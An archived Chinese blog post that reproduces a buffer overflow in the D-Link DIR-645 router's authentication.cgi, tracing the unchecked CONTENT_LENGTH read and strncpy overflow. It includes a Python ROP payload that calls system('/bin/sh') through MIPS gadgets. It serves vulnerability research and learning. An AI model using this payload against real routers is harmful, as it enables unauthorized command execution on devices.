---
title: Dlink-DIR645溢出漏洞复现
author: 1uckyc
blog_name: 1uckyc's blog
blog_url: https://1uckyc.github.io/
source_url: https://1uckyc.github.io/2024/03/11/Dlink-DIR645%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0
published_at: '2024-03-11'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- iot
summary: DIR-645溢出漏洞复现和DIR-815溢出漏洞非常相似，相当于再巩固一遍吧。authentication.cgi中post请求时CONTENT_LENGTH没有限制，后续作为read参数造成溢出
license: 版权归原作者所有
content_hash: sha256:743282b37278ee73a4a16dcf702e2a986d0e3087d5ab36c01a00012fa32a4681
---

> **原文标题**：Dlink-DIR645溢出漏洞复现
> **作者 / 博客**：1uckyc（[1uckyc's blog](https://1uckyc.github.io/)）
> **原文链接**：<https://1uckyc.github.io/2024/03/11/Dlink-DIR645%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0>
> **发布日期**：2024-03-11 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### DIR-645溢出漏洞复现

和DIR-815溢出漏洞非常相似，相当于再巩固一遍吧。
authentication.cgi中post请求时CONTENT_LENGTH没有限制，后续作为read参数造成溢出

###### 漏洞利用分析

根据漏洞信息、漏洞出现在authentication.cgi，也是指向./htdocs/cgibin的符号链接

![](./images/01.webp)

当为post请求时，读取CONTENT_LENGTH和CONTENT_TYPE的值，若不为空，read( stdin , v71 , CONTENT_LENGTH ) ，这里stdin即为POST中的body数据，而v71也是固定长度的，所以这里存在溢出，然后观察一下怎么完整走完改函数，就可以控制程序流了

![](./images/02.webp)

![](./images/03.webp)

这里利用for循环来分别定位数据中的id=、password=，并取走对应内容计算长度

![](./images/04.webp)

然后依据i来将数据strncpy到v67中，而这里strncpy的长度参数居然用的源数据长度，所以这里也可以造成溢出，这里如果使id数据过长会导致后续strncpy失败，所以id数据尽量短写，利用password来溢出

![](./images/05.webp)

![](./images/06.webp)

后续就没什么影响的内容了，直接执行就好

###### 漏洞测试

函数退出时的操作：

![](./images/07.webp)

尝试一下溢出测试偏移

![](./images/08.webp)

之后和DIR-815溢出漏洞就一样了，确定libc_base，利用mipsrop找到合适的gadget
注 addiu $s5,$sp,0x10是将$sp+0x10的值存到 $s5

![](./images/09.webp)

![](./images/10.webp)

```python
pad = b"A"*(0x408-0x8-0xa)
pad += p32(system_addr-1)		# s0
pad +=  b'a'*4 			# s1
pad += b'a'*4				# s2
pad += b'a'*4				# s3
pad += b'a'*4				# s4
pad += p32(libuc_base + gadget2)	# s5
pad += b'a'*4				# s6
pad += b'a'*4				# s7
pad += b'a'*4				# fp
pad += p32(libuc_base + gadget1)	# ra
pad += b'c'*0x10
pad += b'/bin/sh'
```

###### 构造payload

确定好偏移，就可以控制程序流了

![](./images/11.webp)

还是一样的原因，用户模拟qemu执行不了system(‘/bin/sh’)
系统模拟：
<https://bbs.kanxue.com/thread-272318.htm#msg_header_h2_4>
